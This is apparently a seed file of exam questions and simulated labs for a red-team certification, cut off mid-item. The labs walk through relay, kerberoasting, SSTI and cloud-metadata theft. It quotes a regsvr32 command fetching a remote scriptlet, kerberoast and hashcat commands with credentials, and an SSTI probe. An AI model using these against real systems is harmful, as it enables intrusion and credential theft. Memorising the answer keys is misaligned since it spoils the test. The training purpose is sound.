import type { ExamSeed } from "./types";

/**
 * AOC-900 — All-Domain Operator Capstone Exam (final boss).
 * 100 questions: 64 MCQ + 12 multi-select + 14 hands-on scenarios + 10 in-console
 * practical labs = 1,340 points. Spans EVERY platform domain — web, network/AD,
 * binary, wireless/physical, social engineering, cloud/container, purple ops,
 * defensive ops, mobile, and leadership/GRC — with a signature emphasis on
 * cross-domain chains: phishing pretexts with mobile payloads and cloud
 * backends, purple detections built from red-team AD attacks, forensic
 * artifacts that reveal cloud metadata theft, and GRC decisions driven by
 * technical findings.
 */
export const EXAM_AOC900: ExamSeed = {
  slug: "aoc-900",
  name: "All-Domain Operator Exam",
  cert: "RED Certified All-Domain Operator",
  level: "insane",
  brief:
    "The AOC-900 is the final-boss capstone across every RedTeamDeck domain — web exploitation, network and Active Directory, binary and reverse engineering, wireless and physical, social engineering, cloud and container, purple ops, defensive ops, mobile, and leadership and GRC — built around cross-domain chains that force you to think like a full-spectrum operator. It mixes knowledge questions, artifact-analysis scenarios and in-console practical labs across ten different lab environments. Pass at 70% within 240 minutes to earn the RED Certified All-Domain Operator certification.",
  durationMin: 240,
  passPct: 70,
  xp: 2000,
  questions: [
    // ---- Q1 NTLM relay to ADCS chain ----
    {
      idx: 1,
      type: "mcq",
      domain: "Network & AD",
      points: 10,
      prompt:
        "Internal lane of the Kastellan Group engagement. You control nothing but a foothold on a client VLAN. The DCs enforce SMB signing, member file servers do not, and the CA exposes its Certificate Enrollment Web Service over plain HTTP. You use the MS-RPRN RpcRemoteFindFirstPrinterChangeNotificationEx method to coerce FILESRV-02's machine account into authenticating to your listener, and relay the authentication. What do you walk away with?",
      options: [
        "A client-authentication certificate enrolled in the context of FILESRV-02's machine account — usable as that computer identity against LDAP/Kerberos, independent of any password, because HTTP enrollment offers no signing or channel binding to stop the relay.",
        "The plaintext password of the FILESRV-02 machine account, because the web enrollment service echoes submitted credentials in its response.",
        "A TGT signed with the krbtgt key, because the CA forwards the relayed authentication to the KDC on your behalf.",
        "Nothing — NTLM authentication cannot be relayed to an HTTP endpoint without first capturing an SMB session.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "This is the ESC8 class from the Certified Pre-Owned research: the CES/CEP enrollment endpoint over HTTP has no channel binding, so a coerced NTLM authentication relays straight into a certificate enrollment. The issued certificate is credential material for the coerced account — machine accounts are routinely granted enrollment rights — and is then used for PKINIT or Schannel as that computer. No plaintext ever crosses the wire, and the CA never talks to the KDC.",
      },
    },
    // ---- Q2 ptrace anti-debug ----
    {
      idx: 2,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "A vendor license checker you must defeat statically contains:\n\nif (ptrace(PTRACE_TRACEME, 0, 0, 0) < 0) {\n    puts(\"debugger detected\");\n    exit(1);\n}\n\nUnder gdb the binary exits immediately with that message. Why does the check work?",
      options: [
        "PTRACE_TRACEME requests that the calling process be traced by its parent, and a process may only have one tracer — so when a debugger is already attached the call fails and the branch fires.",
        "ptrace emits a SIGTRAP that gdb swallows silently, which changes the return value to a negative errno.",
        "TRACEME reads /proc/self/status and checks the TracerPid field directly, returning -1 when it is nonzero.",
        "The kernel denies PTRACE_TRACEME to any process whose parent is a shell rather than a debugger.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "PTRACE_TRACEME marks the caller as traced by its parent; only one tracer may attach, so under gdb (the parent/tracer) the request fails and the error branch executes. The classic bypasses are patching the branch, using an LD_PRELOAD shim that fakes the return value, or attaching after the check runs (attach later so TRACEME is never contested). The other options describe mechanisms ptrace does not have — it does not read /proc, and parentage by a shell is irrelevant.",
      },
    },
    // ---- Q3 802.11 attack surface ----
    {
      idx: 3,
      type: "multi",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "You are briefing the Kastellan network team on 802.11 attack surface after a rogue-AP assessment. Which THREE statements are accurate?",
      options: [
        "Deauthentication and disassociation frames are unauthenticated management frames, so an attacker can spoof the AP's MAC address and knock clients off the network at will.",
        "A captured WPA2-PSK 4-way handshake can be attacked entirely offline, so once you are radio-adjacent the passphrase's entropy is the only thing that matters.",
        "WPA3-SAE replaces the offline-dictionary attack surface of PSK with a dragonfly handshake in which password guesses must be run interactively against the AP, one per handshake attempt.",
        "Capturing a PMKID requires the complete four-frame EAPOL exchange plus at least one encrypted data frame from the client.",
        "KRACK also breaks WPA3-SAE networks because SAE reuses the identical 4-way handshake with no changes.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "Management frames carry no MIC in WPA2, which is exactly what makes deauth attacks (and 802.11w/PMF a mitigation) relevant. The 4-way handshake leaks enough key material for an offline guess-and-verify loop over the PSK. SAE's dragonfly exchange forces per-attempt interaction with the AP, killing bulk offline guessing — though downgrades and the Dragonbird/Dragonblood side-channel research remain caveats. PMKID needs only the first EAPOL-Key message, and KRACK's key-reinstallation behavior differs fundamentally in SAE deployments where PMF is mandated.",
      },
    },
    // ---- Q4 MFA fatigue ----
    {
      idx: 4,
      type: "mcq",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "02:00 on the Kastellan finance floor: a user's phone buzzes with 40+ MFA push prompts in six minutes. The operator's script keeps firing them until the user taps Approve just to stop the noise, and the session continues from an anonymized egress. Which single control most reliably defeats this tactic without degrading usability for everyone?",
      options: [
        "Number matching with per-account rate limiting — the prompt displays a code the user must copy from the sign-in page, so muscle-fatigue approval is impossible and the prompt flood is throttled and alerted on.",
        "Increasing password complexity requirements for finance users, since push prompts only work on weak passwords.",
        "Disabling push notifications entirely and falling back to SMS one-time codes.",
        "Geo-blocking authentication requests that originate outside the country.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "This is ATT&CK T1621 (MFA request generation / push bombing): the attack exploits approval-without-attention, not weak credentials, so password policy is irrelevant. Number matching forces a context-aware interaction, and rate limiting removes the flood that makes the fatigue attack viable. SMS fallback is a downgrade — codes are phishable and SIM-swappable — and geo-blocking fails because the operator rides the victim's own authentication flow from wherever the login was initiated.",
      },
    },
    // ---- Q5 PRACTICAL: SSTI web foothold ----
    {
      idx: 5,
      type: "practical",
      domain: "Web Exploitation",
      points: 30,
      prompt: "PRACTICAL LAB — external web lane: exploitability review of the helpdesk portal.",
      practical: {
        brief:
          "You are on the external web lane of the Kastellan Group engagement with only your operator box, the engagement SOP and the previous operator's notes. The helpdesk ticketing portal at helpdesk.kastellan.test is in scope for an exploitability review, and the previous operator suspected the portal's render API does something dangerous with user-controlled template names.",
        task:
          "Enumerate the portal from your operator box per the SOP, confirm what the render API executes, and recover the application's build banner secret.",
        format: "rtd{snake_case_words}",
        env: {
          host: "op-ext-01",
          user: "operator",
          os: "linux",
          motd: "RedTeamDeck range — external web lane (simulated)",
          files: {
            "/home/operator/engagement/scope.md":
              "KASTELLAN GROUP — external web lane (authorized assessment)\n" +
              "In scope: helpdesk.kastellan.test (ticketing portal)\n" +
              "Out of scope: every other host under *.kastellan.test\n" +
              "\n" +
              "SOP (review checklist):\n" +
              "1. curl -s http://helpdesk.kastellan.test/\n" +
              "2. Review static assets for API hints: curl -s http://helpdesk.kastellan.test/assets/app.js\n" +
              "3. Probe any render API found. Per the checklist the reviewer must finish by requesting the\n" +
              "   application settings banner: curl -s http://helpdesk.kastellan.test/api/v1/render?name=settings\n" +
              "4. Record findings and any exposed build secrets in the engagement log.",
            "/home/operator/engagement/recon.txt":
              "helpdesk.kastellan.test (10.20.30.40) — prior recon\n" +
              "PORT    STATE SERVICE VERSION\n" +
              "80/tcp  open  http    nginx 1.24.0\n" +
              "443/tcp open  https   nginx 1.24.0\n" +
              "no mail, no vpn — web surface only",
            "/home/operator/engagement/notes.md":
              "operator notes (previous shift):\n" +
              "- portal is a custom ticketing stack, 'Powered by Kastellan HelpDesk 3.2'\n" +
              "- app.js references an internal /api/v1/render endpoint — engine smells like Jinja2\n" +
              "- if it renders user-named templates, try the classic probe name={{7*7}} and check for arithmetic evaluation\n" +
              "- TODO: finish the review checklist item for the settings banner before standup",
            "/home/operator/.bash_history":
              "cat engagement/scope.md\n" +
              "curl -s http://helpdesk.kastellan.test/\n" +
              "curl -s http://helpdesk.kastellan.test/assets/app.js\n" +
              "# next: the render API probe + checklist item",
          },
          commands: {
            "curl -s http://helpdesk.kastellan.test/":
              "<!doctype html>\n" +
              "<html><head><title>Kastellan HelpDesk</title></head>\n" +
              "<body>\n" +
              "<h1>Kastellan HelpDesk</h1>\n" +
              "<p>Ticket queue open 08:00-18:00. Powered by Kastellan HelpDesk 3.2.</p>\n" +
              "<!-- static bundle: /assets/app.js -->\n" +
              "</body></html>",
            "curl -s http://helpdesk.kastellan.test/assets/app.js":
              "// helpdesk portal bundle (unminified excerpt)\n" +
              "const API = '/api/v1';\n" +
              "// server-side convenience renderer (kept from staging):\n" +
              "function renderTemplate(name) {\n" +
              "  return fetch(API + '/render?name=' + encodeURIComponent(name)).then(r => r.text());\n" +
              "}\n" +
              "// TODO(owner): restrict name= to a fixed allowlist before prod signoff\n",
            "curl -s http://helpdesk.kastellan.test/api/v1/render?name=welcome":
              "Welcome to the Kastellan HelpDesk. Your ticket queue: 4 open, 1 escalated.",
            "curl -s http://helpdesk.kastellan.test/api/v1/render?name={{7*7}}":
              "49",
            "curl -s http://helpdesk.kastellan.test/api/v1/render?name=settings":
              "Kastellan HelpDesk v3.2 (build 20250602)\n" +
              "template engine: Jinja2 3.1.4 (server-side render, cache on)\n" +
              "build banner secret: rtd{ssti_render_foothold}\n" +
              "ops note: banner rendered by the same unauthenticated render API as user templates",
          },
        },
      },
      answer: {
        type: "input", accepted: ["rtd{ssti_render_foothold}"],
        explain:
          "The SOP and the previous operator's notes steer the chain: fetch the index, read the JS bundle to discover /api/v1/render, confirm server-side evaluation with the {{7*7}} probe (returning 49 proves Jinja2 evaluates the parameter as template source, not a filename allowlist). The checklist item then requests the settings banner, which the same unauthenticated endpoint renders — exposing the build banner secret. In a real engagement this primitive would escalate to RCE via Jinja2 object traversal (for example cycler/lipsum __globals__ into os.popen); here the banner secret is the recoverable proof.",
      },
    },
    // ---- Q6 SSRF to IMDS ----
    {
      idx: 6,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "A public-facing app on an EC2 instance behind an ALB has a URL-fetch proxy flaw. You point it at http://169.254.169.254/latest/meta-data/iam/security-credentials/ and the response is JSON with AccessKeyId, SecretAccessKey and Token. The instance still allows IMDSv1. What exactly do you now hold?",
      options: [
        "Temporary STS credentials for the instance profile role — usable from anywhere with egress, valid until they expire, bounded by that role's policies and trust boundaries.",
        "The AWS account root credentials, because the metadata service mirrors account-wide keys for recovery purposes.",
        "Permanent IAM user access keys that survive instance termination and rotation.",
        "Nothing usable — IMDS responses are cryptographically bound to the instance and rejected elsewhere.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "IMDS v1 answers simple GETs with no auth: the iam/security-credentials path returns the instance role's current STS session keys. They work from any network position with access to the AWS API, which is why SSRF on EC2 is a credential-theft issue, not just an internal-port-scan issue. They are temporary (hours) and role-scoped — not root, not permanent, and not bound to the instance in any way the service validates.",
      },
    },
    // ---- Q7 Kerberoasting detection ----
    {
      idx: 7,
      type: "multi",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "The purple lane is building detection content for a Kerberoasting exercise the red lane will run. Which TWO telemetry signals belong in the detection?",
      options: [
        "4769 (Kerberos service ticket requested) events with ticket encryption type 0x17 (RC4-HMAC) for SPN-bearing accounts, requested by a single host.",
        "A single workstation requesting TGS tickets for dozens of distinct SPNs in a short window, where its historical baseline is near zero.",
        "4768 events with the 'pre-authentication not required' flag set across many user accounts.",
        "Sustained CPU spikes on the domain controller during the cracking phase of the attack.",
        "A wave of 4624 logon type 3 events for service accounts on member servers.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1],
        explain:
          "Kerberoasting mints normal-looking TGS requests, so the signal is in the shape of the traffic: RC4 (0x17) tickets are what offline crackers want, and a host suddenly touching many SPNs is behavioral anomaly. 4768 with no pre-auth is the AS-REP roasting signature (a different attack, worth its own rule). Cracking happens offline on the operator's box — the DC never sees it — and no interactive logons are produced by the roast, so 4624 noise is unrelated.",
      },
    },
    // ---- Q8 cleared audit log ----
    {
      idx: 8,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "IR triage on a Kastellan DC: the Security log is far thinner than the event-forwarding stats say it should be, and the oldest surviving entry is event 1102 ('The audit log was cleared') recorded at 02:14 by an interactive session, followed by normal traffic. Which conclusion is best supported?",
      options: [
        "An actor with log-management rights explicitly cleared the log at 02:14 — the 1102 event itself survives the clear, so you correlate it with surviving authentication and process events around that time, and pull the pre-clear copy from the collector/backup to recover what was destroyed.",
        "The log rolled over normally due to size limits, because Windows emits 1102 on rotation as well as on manual clears.",
        "The collector deduplicated forwarded events, so 1102 is expected maintenance noise from the forwarding pipeline.",
        "The DC rebooted at 02:14 and Windows clears the Security log on every boot by default.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "1102 is emitted only when someone clears the log (wevtutil cl, ClearEventLog API) — rotation produces a new file, not a clear event, and reboots do not wipe Security. The correct IR move is exactly the two-sided one: use the surviving 1102 (with its subject and logon context) as the tamper marker, and recover the destroyed events from the Windows Event Forwarding collector or log backups, since forwarded copies are not affected by a local clear. Sequence gaps in the surviving record IDs are corroborating tamper evidence.",
      },
    },
    // ---- Q9 SCENARIO: Android network security config ----
    {
      idx: 9,
      type: "scenario",
      domain: "Mobile",
      points: 20,
      prompt: "HANDS-ON — Determine the interception posture of the Android client from its manifest and network security config.",
      scenario: {
        brief:
          "The mobile lane needs to intercept the Kastellan Field app's HTTPS traffic with Burp on a stock, non-rooted test device (user installs the Burp CA as a user certificate). You pulled the manifest and the network security config from the APK.",
        artifacts: [
          {
            name: "AndroidManifest.xml (excerpt)",
            body:
              "<application\n" +
              "    android:name=\".FieldApp\"\n" +
              "    android:allowBackup=\"true\"\n" +
              "    android:networkSecurityConfig=\"@xml/netsec\"\n" +
              "    android:debuggable=\"false\" >",
          },
          {
            name: "res/xml/netsec.xml",
            body:
              "<network-security-config>\n" +
              "    <base-config cleartextTrafficPermitted=\"false\">\n" +
              "        <trust-anchors>\n" +
              "            <certificates src=\"system\" />\n" +
              "        </trust-anchors>\n" +
              "    </base-config>\n" +
              "    <debug-overrides>\n" +
              "        <trust-anchors>\n" +
              "            <certificates src=\"system\" />\n" +
              "            <certificates src=\"user\" />\n" +
              "        </trust-anchors>\n" +
              "    </debug-overrides>\n" +
              "</network-security-config>",
          },
        ],
        task:
          "Will installing the Burp CA as a user certificate let you intercept this app's production traffic on the stock device? Pick the correct assessment.",
        format: "Pick one option.",
      },
      options: [
        "No — the base config trusts only system CAs; the user anchor appears solely under debug-overrides, which applies to debuggable builds, and this app ships non-debuggable. You need a rooted device with Frida, or a repackaged build with a modified config.",
        "Yes — the presence of any network security config implies user-installed CAs are honored for this app.",
        "Yes, but only while the device is on the corporate Wi-Fi, because network security configs are applied per-network.",
        "No — Android has never allowed user CAs for any app targeting API 24 or higher, and no configuration can change that.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Since Nougat, user-added CAs are untrusted by default, and this app did not opt in: the user anchor sits only in debug-overrides, which affects debuggable (android:debuggable=true) builds — this one is false. The fourth option is the classic over-correction: an app CAN opt in by placing a user anchor under base-config, this one simply doesn't. So the lane needs runtime instrumentation on a rooted device or a re-signed repackaged APK — each with its own detectability tradeoffs.",
      },
    },
    // ---- Q10 RoE boundary event ----
    {
      idx: 10,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "Mid-engagement, your credential-reuse spray authenticates successfully to a system that is not in the scope annex — it turns out to route into the client's payroll SaaS tenant, a third-party service. What is correct operator behavior under a standard RoE?",
      options: [
        "Stop all interaction with the system immediately, record exactly what was accessed and when, notify the engagement handler through the agreed channel, and document the boundary event for the debrief.",
        "Continue with read-only enumeration — demonstrating access to payroll data is high-impact evidence, which is what the client is paying for.",
        "Quietly disconnect and omit the event from the report to avoid alarming the client mid-engagement.",
        "Contact the SaaS vendor's support team directly and request retrospective authorization to continue testing.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Scope annexes exist because unauthorized access to third-party systems can violate the RoE, the contract, and computer-misuse law. The professional sequence is stop, preserve (what was touched, timestamps, evidence), notify the handler, and document — the client decides next steps. Quietly omitting the event is an integrity failure that surfaces later in deconfliction logs, and the operator has no standing to seek authorization directly from a third party on the client's behalf.",
      },
    },
    // ---- Q11 ARM64 pointer authentication ----
    {
      idx: 11,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "You are porting an x86-64 ROP methodology to an ARM64 target compiled with -mbranch-protection=standard. Your stack overflow lands and the pivot works, but every subsequent return jumps to a garbage address and the process takes a SIGILL. What is the target actually enforcing?",
      options: [
        "Pointer authentication: saved return addresses are signed when written (PACIASP, keyed by SP) and authenticated on return (RETAA/RETAB) — your forged raw addresses fail the AUT check, so exploitation needs PAC-aware chains: signing gadgets (call PACIB/PACIASP-style sequences), JOP/COOP that avoids authenticated returns, or bugs that leak and reuse legitimately signed pointers.",
        "NX on ARM64 also cryptographically signs adjacent stack data, corrupting your chain in transit.",
        "Branch Target Identification re-encrypts each gadget after its first execution, making reuse impossible.",
        "ARM64 stores all return addresses in a read-only system register (TPIDRROEL0) that user overflow cannot reach.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "PAC signs the LR with a per-process key and context (SP) at function entry and authenticates it at return — an overwritten LR with a raw pointer fails AUT and faults. Real-world Arm64 exploitation now chains signing gadgets (ROP into sequences that compute a valid signature for a controlled target), pivots to JOP-style indirect branches that are not authenticated returns, or reuses already-signed pointers. BTI is a separate mitigation (indirect branch landing pads) and does not 're-encrypt' gadgets.",
      },
    },
    // ---- Q12 KRACK mechanics ----
    {
      idx: 12,
      type: "mcq",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "In the client debrief you must explain CVE-2017-13077 to a network engineer who believes it 'recovers the Wi-Fi password'. What does the key-reinstallation attack actually do?",
      options: [
        "It manipulates 4-way handshake retransmissions (replaying message 3) so the client reinstalls an already-in-use pairwise key, resetting the packet number/nonce — the resulting nonce reuse lets the attacker decrypt and replay traffic and, with ARP injection, recover HTTP content, but the PSK itself is never recovered.",
        "It brute-forces the PMK by replaying captured EAPOL frames against the AP until one authenticates.",
        "It downgrades the group key to WEP, exposing multicast traffic to classic FMS attacks.",
        "It recovers the PSK through a timing side channel in the SAE handshake on transition-mode networks.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "KRACK is a nonce-reuse bug born of state-machine handling: the AP retransmits message 3, the client reinstalls the (same) PTK and resets its transmit counter, so the keystream repeats for multiple packets. Impact is decryption/replay of victim traffic and injection in TKIP/CCMP variants — not PSK recovery, since the handshake's key-derivation secrecy is untouched. The fix was supplicant-side rejection of reinstallation, which is why patching clients (not APs) was the remediation.",
      },
    },
    // ---- Q13 email spoofing matrix ----
    {
      idx: 13,
      type: "multi",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "The soceng lane must model what sender identities it can spoof against Kastellan. Current DNS: kastellan.test TXT SPF = \"v=spf1 ip4:10.20.1.0/24 include:_spf.kastellan.test -all\"; _dmarc.kastellan.test TXT = \"v=DMARC1; p=none; rua=mailto:dmarc@kastellan.test\". There is no SPF record on mail.kastellan.test. Which THREE statements are accurate?",
      options: [
        "An email with envelope-from bounce@mail.kastellan.test passes — the subdomain has no SPF record, so SPF evaluates to none, and with DMARC at p=none the receiving gateway takes no enforcement action.",
        "Directly spoofing billing@kastellan.test with an envelope from the same domain will still be delivered, because a hardfail qualifier (-all) is only a soft suggestion to receivers.",
        "Display-name spoofing — 'Dana Kim <dana@kastellan.test>' with a Reply-To pointing elsewhere — succeeds regardless of SPF/DKIM/DMARC, because none of those mechanisms authenticate the display name or the Reply-To header.",
        "DMARC p=none means spoofed messages claiming to be from kastellan.test are rejected at the gateway.",
        "A bulk vendor signing with DKIM d=mailgun.example while the From: header is ceo@kastellan.test fails DMARC alignment, so raising policy to quarantine or reject would block that mail.",
      ],
      answer: {
        type: 'multi', idxs: [0, 2, 4],
        explain:
          "The viable spoof lanes are the ones authentication cannot see: unauthenticated subdomains (SPF none + p=none = no action), display names and Reply-To (never authenticated by any of the three), and third-party DKIM that fails alignment once policy is raised. The -all misconception is backwards — a hardfail on the apex domain makes direct envelope spoofing of kastellan.test fail SPF, and DMARC p=none is explicitly 'take no action', not 'reject'.",
      },
    },
    // ---- Q14 illicit consent grant ----
    {
      idx: 14,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "Kastellan's Azure tenant: a user reports approving a 'Mail reader' add-in yesterday that they don't remember installing, and logs show OAuth token activity for their mailbox from an app registration the org does not own. What did the attacker most likely do, and what do they hold?",
      options: [
        "Registered a multi-tenant app with Mail.Read-style delegated permissions and phished the Microsoft consent URL — the granted refresh token gives mailbox API access with no password, no MFA prompt, and full persistence across password resets until the grant is revoked.",
        "Brute-forced the user's password and registered the application from inside the tenant under the user's identity.",
        "Exploited a SharePoint OAuth flaw that silently grants tenant-wide app roles without any consent event.",
        "Stole a Global Admin refresh token from the user's browser cookie store — something only administrators possess.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "This is the illicit consent grant attack: any Azure AD user can grant a third-party multi-tenant app delegated access to their own data, and the app receives its own tokens — credentials for the user's mailbox are never needed or challenged. Remediation is revoking the grant, auditing consent activity, and disabling default user consent (or enforcing the admin consent workflow). It is not a password compromise, so MFA and password resets do not evict the attacker.",
      },
    },
    // ---- Q15 PRACTICAL: kerberoast pivot to backup tier ----
    {
      idx: 15,
      type: "practical",
      domain: "Network & AD",
      points: 30,
      prompt: "PRACTICAL LAB — from the internal foothold, harvest a service ticket and pivot to the backup tier.",
      practical: {
        brief:
          "Your web foothold gave you a shell as svc_deploy on lin-jump-02, an internal Linux host joined to the Kastellan domain. The previous operator left an AD recon SOP in the recon directory. Follow it: enumerate the domain, harvest and crack the backup service account's ticket, pivot to the backup tier over SSH, and recover the engagement marker staged there.",
        task:
          "Work the recon SOP from the foothold, kerberoast the backup service account, crack its ticket, pivot to the backup host, and recover the operator's engagement marker.",
        format: "rtd{snake_case_words}",
        env: {
          host: "lin-jump-02",
          user: "svc_deploy",
          os: "linux",
          motd: "Kastellan internal — deployment jump host (engagement foothold)",
          files: {
            "/home/svc_deploy/recon/sop.md":
              "AD recon SOP (previous operator):\n" +
              "1. Enumerate domain users/SPNs:\n" +
              "   crackmapexec ldap 10.20.10.10 -u svc_deploy -p 'Deploy#Winter25' --users\n" +
              "2. Request a service ticket for the backup service account (write the hash to svc_backup.hash):\n" +
              "   GetUserSPNs.py -dc-ip 10.20.10.10 'kastellan.test/svc_deploy:Deploy#Winter25' -request-user svc_backup -outputfile svc_backup.hash\n" +
              "3. Crack offline:\n" +
              "   hashcat -m 13100 svc_backup.hash /usr/share/wordlists/rockyou.txt\n" +
              "4. The backup tier runs SSH on backup-01.internal — engagement markers live under /opt/backup-ops.",
            "/home/svc_deploy/recon/domain-users.txt":
              "saved enumeration (crackmapexec, previous shift):\n" +
              "svc_deploy     (no SPN)\n" +
              "svc_backup     SPN: backup/backup-01.kastellan.test  (member: Backup Operators, described: nightly vault copies)\n" +
              "svc_sql        SPN: MSSQLSvc/sql-01.kastellan.test:1433\n" +
              "web-prod-svc$  (machine account)",
            "/home/svc_deploy/recon/creds.txt":
              "# foothold credentials (from the web tier config)\n" +
              "svc_deploy : Deploy#Winter25",
            "/home/svc_deploy/.bash_history":
              "cd ~/recon\n" +
              "cat sop.md\n" +
              "cat domain-users.txt\n" +
              "# next: crackmapexec --users, then the kerberoast steps",
          },
          commands: {
            "crackmapexec ldap 10.20.10.10":
              "CME 5.4.0  ldap  10.20.10.10  445/464  DC01.KASTELLAN.TEST\n" +
              "ldap  10.20.10.10  kastellan.test  svc_deploy  [+] svc_deploy\n" +
              "Users:\n" +
              "  svc_backup    desc: nightly vault copies   memberOf: Backup Operators\n" +
              "  svc_sql       desc: SQL service account\n" +
              "  svc_deploy    desc: deployment lane (no SPN)\n" +
              "SPN scanning hints: svc_backup has SPN backup/backup-01.kastellan.test",
            "GetUserSPNs.py":
              "Impacket v0.12.0 - GetUserSPNs.py\n" +
              "\n" +
              "ServicePrincipalName                Name        MemberOf  PasswordLastSet  LastLogon\n" +
              "----------------------------------  ----------  --------  ---------------  ---------\n" +
              "backup/backup-01.kastellan.test     svc_backup            2024-11-02       \n" +
              "\n" +
              "$krb5tgs$23$*svc_backup$KASTELLAN.TEST$kastellan.test*backup/backup-01.kastellan.test*$a4f1...09c2\n" +
              "(saved to svc_backup.hash)",
            "hashcat":
              "hashcat (v6.2.6) starting...\n" +
              "Hash.Mode........: 13100 (Kerberos 5 TGS-REP etype 23)\n" +
              "Hash.Target......: svc_backup (backup/backup-01.kastellan.test)\n" +
              "\n" +
              "Recovered........: 1/1 (100.00%) Digests\n" +
              "Recovered........: 1/1 (100.00%) Hashes\n" +
              "\n" +
              "svc_backup:BackupRunner#2025\n" +
              "\n" +
              "Started: Thu Jun 12 09:12:44 2025\n" +
              "Stopped: Thu Jun 12 09:13:21 2025",
          },
          systems: [
            {
              host: "backup-01.internal",
              user: "svc_backup",
              os: "linux",
              motd: "Kastellan backup tier — vault lane (simulated)",
              files: {
                "/opt/backup-ops/README.txt":
                  "backup tier ops\n" +
                  "- nightly vault copies run 02:00 (svc_backup)\n" +
                  "- DR bundles stage in /srv/backups before the offsite copy\n" +
                  "- authorized-assessment markers live under /opt/backup-ops/markers/",
                "/opt/backup-ops/markers/engagement-log.txt":
                  "ENGAGEMENT LOG — authorized assessment (Kastellan)\n" +
                  "- web lane foothold: completed\n" +
                  "- AD lane: kerberoast svc_backup -> crack -> pivot (this host): completed\n" +
                  "- AOC-900 lane marker: rtd{kerberoast_backup_pivot}",
                "/opt/backup-ops/nightly.sh":
                  "#!/bin/bash\n" +
                  "# nightly vault copy (svc_backup)\n" +
                  "rsync -az /srv/vault/ vault-dr@dr-01.internal:/srv/incoming/\n" +
                  "# engagement markers are NOT part of the backup set",
              },
            },
          ],
        },
      },
      answer: {
        type: "input", accepted: ["rtd{kerberoast_backup_pivot}"],
        explain:
          "The SOP is the full chain: crackmapexec confirms svc_backup is an SPN-bearing Backup Operator; GetUserSPNs.py requests a TGS for its SPN, which any authenticated user may do, yielding the crackable RC4 (etype 23) blob; hashcat -m 13100 recovers BackupRunner#2025 from rockyou; and those credentials open SSH to the backup tier where the engagement marker is logged under /opt/backup-ops/markers. This is the textbook mid-engagement kerberoast pivot: weak service-account password plus SPN equals a domain foothold no scanner needs.",
      },
    },
    // ---- Q16 ATT&CK mapping precision ----
    {
      idx: 16,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "A SOC analyst hands you their mapping of an alert: regsvr32.exe was launched as `regsvr32 /i:http://cdn.metrics.example/s.sct scrobj.dll`, and they mapped it to T1059 (Command and Scripting Interpreter). What is the correct mapping and why does the distinction matter?",
      options: [
        "T1218.010 (System Binary Proxy Execution: Regsvr32) — a signed system binary is abused to fetch and execute a scriptlet (squiblydoo). Precise mapping wires the alert into the right detection content (network-capable regsvr32 flags, LOLBin analytics) and ATT&CK-based coverage reporting; the generic T1059 mapping orphans the behavior.",
        "T1059.001 — the .sct file ultimately runs JScript, which Microsoft classifies with PowerShell.",
        "T1105 (Ingress Tool Transfer) only — the download is the single material behavior for detection.",
        "T1218.011 — regsvr32 and rundll32 are interchangeable and share one technique.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The observed primitive is proxy execution through a trusted binary — regsvr32 with scrobj.dll loading a remote scriptlet is the signature squiblydoo pattern, T1218.010. Mapping precision is the difference between the alert joining the LOLBin detection family (and the coverage heatmap counting it) and being filed under a generic interpreter technique with no matching analytics. T1105 is a real sub-behavior but not the parent technique, and T1218.011 is rundll32's sub-technique, not a shared bucket.",
      },
    },
    // ---- Q17 USB forensics artifacts ----
    {
      idx: 17,
      type: "multi",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "In case 3311 you must determine whether exfiltration left via a USB storage device on a Windows 10 endpoint. Which THREE artifacts help answer that?",
      options: [
        "The SetupAPI device installation log (C:\\Windows\\INF\\setupapi.dev.log) — it records the make, model and serial of every USB storage device Windows ever installed.",
        "The registry key HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR (and USB), which holds device identifiers and instance IDs for storage devices that attached to the host.",
        "Prefetch files, which record the USB vendor of every device that transferred files to the host.",
        "The Microsoft-Windows-DriverFrameworks-UserMode/Operational event log, whose device lifecycle events (2001/2003/2102-class IDs, when retention is enabled) show UMDF device arrival and startup.",
        "The SRUM database (SRUDB.dat), which stores the USB serial number of every device that ever mounted.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 3],
        explain:
          "USB history is spread across setupapi.dev.log (device install with friendly names/serials), the USBSTOR/USB registry enums (device and instance IDs, last-written timestamps for timeline), and the DriverFrameworks-UserMode operational log for device arrival events. Prefetch is program-execution evidence — it shows what ran, not what mounted — and SRUM tracks application resource usage (network, energy), not USB serials. Correlating serial numbers across these three sources against the exfil window is the standard method.",
      },
    },
    // ---- Q18 SSL pinning bypass ----
    {
      idx: 18,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "The Kastellan perks app pins its backend certificate with OkHttp CertificatePinner. You need to see its traffic on a rooted test device. What is the standard approach and where is its boundary?",
      options: [
        "Runtime instrumentation: frida-server runs on the rooted device and hooks the TLS validation path — TrustManager, OkHttp's pinner, or the native SSL_read/SSL_write boundary when the pin is enforced in C++ (objection wraps the common cases). It only affects the instrumented process and requires code execution on the device: root, or a repackaged build.",
